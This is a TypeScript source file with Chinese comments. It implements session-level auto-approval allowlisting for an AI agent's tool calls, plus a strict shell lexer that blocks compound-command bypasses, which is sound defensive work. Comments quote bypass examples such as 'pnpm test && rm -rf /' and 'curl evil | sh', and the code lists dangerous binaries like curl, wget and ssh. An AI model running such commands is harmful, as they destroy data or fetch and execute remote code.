/**
 * @fileoverview 会话级工具/命令自动审批白名单与 Shell 复合命令防绕过校验器。
 *
 * 安全不变式（Fail-Closed）：
 * 1. 对 Shell / Bash 类工具命令，绝不直接对整行做朴素通配符匹配（防止 `pnpm test*` 被
 *    `pnpm test && rm -rf /`、`pnpm test; curl evil | sh` 或 `pnpm test $(whoami)` 绕过）；
 * 2. 必须先经词法拆解器按未转义的 `&&`、`||`、`;`、`|` 拆分为独立子命令，若包含命令替换
 *    （`$(...)`、反引号）、进程替换（`<(`、`>(`）、换行符、未闭合引号或重定向（`>`、`>>`）
 *    则一律返回 `ok: false` 强制交回人工审批；
 * 3. 只有当拆解出的**每一条子命令**均命中会话白名单规则时，才允许自动放行。
 */

/** 判定某工具名是否属于 Shell 命令执行类别。 */
export function isShellToolName(toolName: string): boolean {
  const lower = toolName.trim().toLowerCase();
  return (
    lower === "bash" ||
    lower === "shell" ||
    lower === "command" ||
    lower === "commandexecution" ||
    lower === "command_execution" ||
    lower === "execute" ||
    lower === "run_command" ||
    lower === "terminal" ||
    lower === "item/commandexecution/requestapproval"
  );
}

/** 判定某工具名是否属于工作区文件修改（非 Shell）类别。 */
export function isFileMutationToolName(toolName: string): boolean {
  const lower = toolName.trim().toLowerCase();
  return (
    lower === "edit" ||
    lower === "write" ||
    lower === "filechange" ||
    lower === "file_change" ||
    lower === "file_edit" ||
    lower === "file_write" ||
    lower === "delete" ||
    lower === "move" ||
    lower === "multiedit" ||
    lower === "notebookedit" ||
    lower === "apply_patch" ||
    lower === "write_file" ||
    lower === "edit_file" ||
    lower === "item/filechange/requestapproval"
  );
}

/** 判定某工具名是否属于纯只读检索/阅读类别。 */
export function isReadOnlyToolName(toolName: string): boolean {
  const lower = toolName.trim().toLowerCase();
  return (
    lower === "read" ||
    lower === "read_file" ||
    lower === "view_file" ||
    lower === "search" ||
    lower === "grep" ||
    lower === "glob" ||
    lower === "list_dir" ||
    lower === "find" ||
    lower === "think"
  );
}

/** 将异构工具名归一化为稳定的白名单前缀类别（如 `bash`、`edit`、`read` 或小写工具名）。 */
export function normalizeApprovalToolCategory(toolName: string): string {
  if (isShellToolName(toolName)) return "bash";
  if (isFileMutationToolName(toolName)) return "edit";
  if (isReadOnlyToolName(toolName)) return "read";
  return toolName.trim().toLowerCase() || "tool";
}

export type ShellSplitResult =
  | { readonly ok: true; readonly segments: readonly string[] }
  | { readonly ok: false; readonly reason: string };

/**
 * 严格词法拆解 Shell 命令：
 * - 正确处理单引号、双引号与反斜杠转义；
 * - 遇换行、命令替换（`$(` / `` ` ``）、进程替换（`<(` / `>(`）、子 Shell 括号（`(` / `)`）、
 *   重定向（`>` / `<`）或后台运算符（单独 `&`）立即判为不安全（Fail-Closed）；
 * - 仅允许按顶层 `&&`、`||`、`;`、`|` 拆分出独立子命令列表。
 */
export function splitShellCompoundCommand(command: string): ShellSplitResult {
  const trimmed = command.trim();
  if (!trimmed) {
    return { ok: false, reason: "Empty shell command" };
  }
  if (/[\r\n]/.test(trimmed)) {
    return { ok: false, reason: "Multiline shell command requires explicit approval" };
  }

  const segments: string[] = [];
  let current = "";
  let inSingle = false;
  let inDouble = false;
  let escaped = false;

  const pushCurrent = (): boolean => {
    const seg = current.trim();
    if (!seg) return false;
    segments.push(seg);
    current = "";
    return true;
  };

  for (let i = 0; i < trimmed.length; i += 1) {
    const ch = trimmed[i]!;
    const next = i + 1 < trimmed.length ? trimmed[i + 1]! : "";

    if (escaped) {
      current += ch;
      escaped = false;
      continue;
    }

    if (inSingle) {
      if (ch === "'") {
        inSingle = false;
      }
      current += ch;
      continue;
    }

    if (inDouble) {
      if (ch === "\\") {
        escaped = true;
        current += ch;
        continue;
      }
      if (ch === "`" || (ch === "$" && next === "(")) {
        return { ok: false, reason: "Command substitution inside double quotes requires explicit approval" };
      }
      if (ch === '"') {
        inDouble = false;
      }
      current += ch;
      continue;
    }

    // 顶层非引号态
    if (ch === "\\") {
      escaped = true;
      current += ch;
      continue;
    }
    if (ch === "'") {
      inSingle = true;
      current += ch;
      continue;
    }
    if (ch === '"') {
      inDouble = true;
      current += ch;
      continue;
    }

    // 禁止命令替换、反引号、子 Shell 与 I/O 重定向绕过
    if (ch === "`") {
      return { ok: false, reason: "Backtick command substitution requires explicit approval" };
    }
    if (ch === "$" && next === "(") {
      return { ok: false, reason: "Subshell command substitution requires explicit approval" };
    }
    if (ch === "(" || ch === ")") {
      return { ok: false, reason: "Subshell grouping requires explicit approval" };
    }
    if (ch === ">" || ch === "<") {
      return { ok: false, reason: "Shell I/O redirection requires explicit approval" };
    }

    // 顶层复合命令分隔符：`&&`、`||`、`;`、`|`；禁止后台 `&`
    if (ch === "&") {
      if (next === "&") {
        if (!pushCurrent()) {
          return { ok: false, reason: "Empty segment before &&" };
        }
        i += 1;
        continue;
      }
      return { ok: false, reason: "Background operator & requires explicit approval" };
    }
    if (ch === "|") {
      if (!pushCurrent()) {
        return { ok: false, reason: "Empty segment before pipe/or" };
      }
      if (next === "|") {
        i += 1;
      }
      continue;
    }
    if (ch === ";") {
      if (!pushCurrent()) {
        return { ok: false, reason: "Empty segment before semicolon" };
      }
      continue;
    }

    current += ch;
  }

  if (escaped || inSingle || inDouble) {
    return { ok: false, reason: "Unterminated quote or escape in shell command" };
  }

  if (!pushCurrent()) {
    return { ok: false, reason: "Trailing operator with empty segment" };
  }

  return { ok: true, segments };
}

/** 将仅支持 `*` 通配符的字面模式编译为锚定正则。 */
function matchSimpleGlob(pattern: string, candidate: string): boolean {
  const escaped = pattern.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*");
  return new RegExp(`^${escaped}$`).test(candidate);
}

/**
 * 校验某次工具调用是否命中会话级自动审批白名单（Fail-Closed）。
 *
 * 白名单条目格式为 `<toolCategory>:<pattern>`（如 `bash:pnpm test*`、`edit:*`、`read:*`）。
 */
export function matchesSessionApprovalAllowlist(
  patterns: readonly string[] | undefined | null,
  toolName: string,
  targetSummary: string,
): boolean {
  if (!patterns || patterns.length === 0) return false;
  const category = normalizeApprovalToolCategory(toolName);
  const rawLower = toolName.trim().toLowerCase();

  const matchingTargetPatterns: string[] = [];
  for (const rawPattern of patterns) {
    const trimmed = rawPattern.trim();
    if (!trimmed) continue;
    const colonIdx = trimmed.indexOf(":");
    if (colonIdx <= 0) continue;
    const prefix = trimmed.slice(0, colonIdx).trim().toLowerCase();
    const prefixCategory = normalizeApprovalToolCategory(prefix);
    const body = trimmed.slice(colonIdx + 1).trim();
    if (!body) continue;
    if (prefix === category || prefix === rawLower || prefixCategory === category) {
      matchingTargetPatterns.push(body);
    }
  }
  if (matchingTargetPatterns.length === 0) return false;

  if (category === "bash") {
    const split = splitShellCompoundCommand(targetSummary);
    if (!split.ok || split.segments.length === 0) {
      return false;
    }
    // 复合命令中每一段都必须独立命中白名单，杜绝 `pnpm test && rm -rf /` 绕过
    return split.segments.every((segment) =>
      matchingTargetPatterns.some((pat) => matchSimpleGlob(pat, segment)),
    );
  }

  const normalizedTarget = targetSummary.trim();
  return matchingTargetPatterns.some((pat) => matchSimpleGlob(pat, normalizedTarget));
}

/** 危险基础命令集合：不允许自动派生宽泛的 `<cmd>*` 通配符，仅允许精确全文匹配。 */
const DANGEROUS_SHELL_BINARIES = new Set([
  "rm",
  "sudo",
  "su",
  "chmod",
  "chown",
  "dd",
  "mkfs",
  "kill",
  "killall",
  "pkill",
  "curl",
  "wget",
  "ssh",
  "scp",
  "eval",
  "sh",
  "bash",
  "zsh",
]);

/**
 * 当用户勾选 `rememberForSession` 且未手工指定 `allowPattern` 时，
 * 按最小权限原则安全派生会话级白名单模式。
 */
export function deriveSafeApprovalPattern(toolName: string, targetSummary: string): string {
  const category = normalizeApprovalToolCategory(toolName);
  const trimmed = targetSummary.trim();

  if (category === "bash") {
    const split = splitShellCompoundCommand(trimmed);
    if (!split.ok || split.segments.length !== 1) {
      // 无法安全拆解或本身为复合命令时仅记住精确原文（实际放行时仍需满足安全词法校验）
      return `bash:${trimmed}`;
    }
    const seg = split.segments[0]!;
    const tokens = seg.split(/\s+/).filter(Boolean);
    const bin = (tokens[0] ?? "").toLowerCase();
    if (!bin || DANGEROUS_SHELL_BINARIES.has(bin)) {
      return `bash:${seg}`;
    }
    // 对 `pnpm test ...`、`git status`、`cargo check` 等常见工具保留前两段前缀
    if (tokens.length >= 2 && !tokens[1]!.startsWith("-")) {
      return `bash:${tokens[0]} ${tokens[1]}*`;
    }
    return `bash:${tokens[0]}*`;
  }

  if (category === "read" || category === "edit") {
    return `${category}:*`;
  }

  return trimmed ? `${category}:${trimmed}` : `${category}:*`;
}
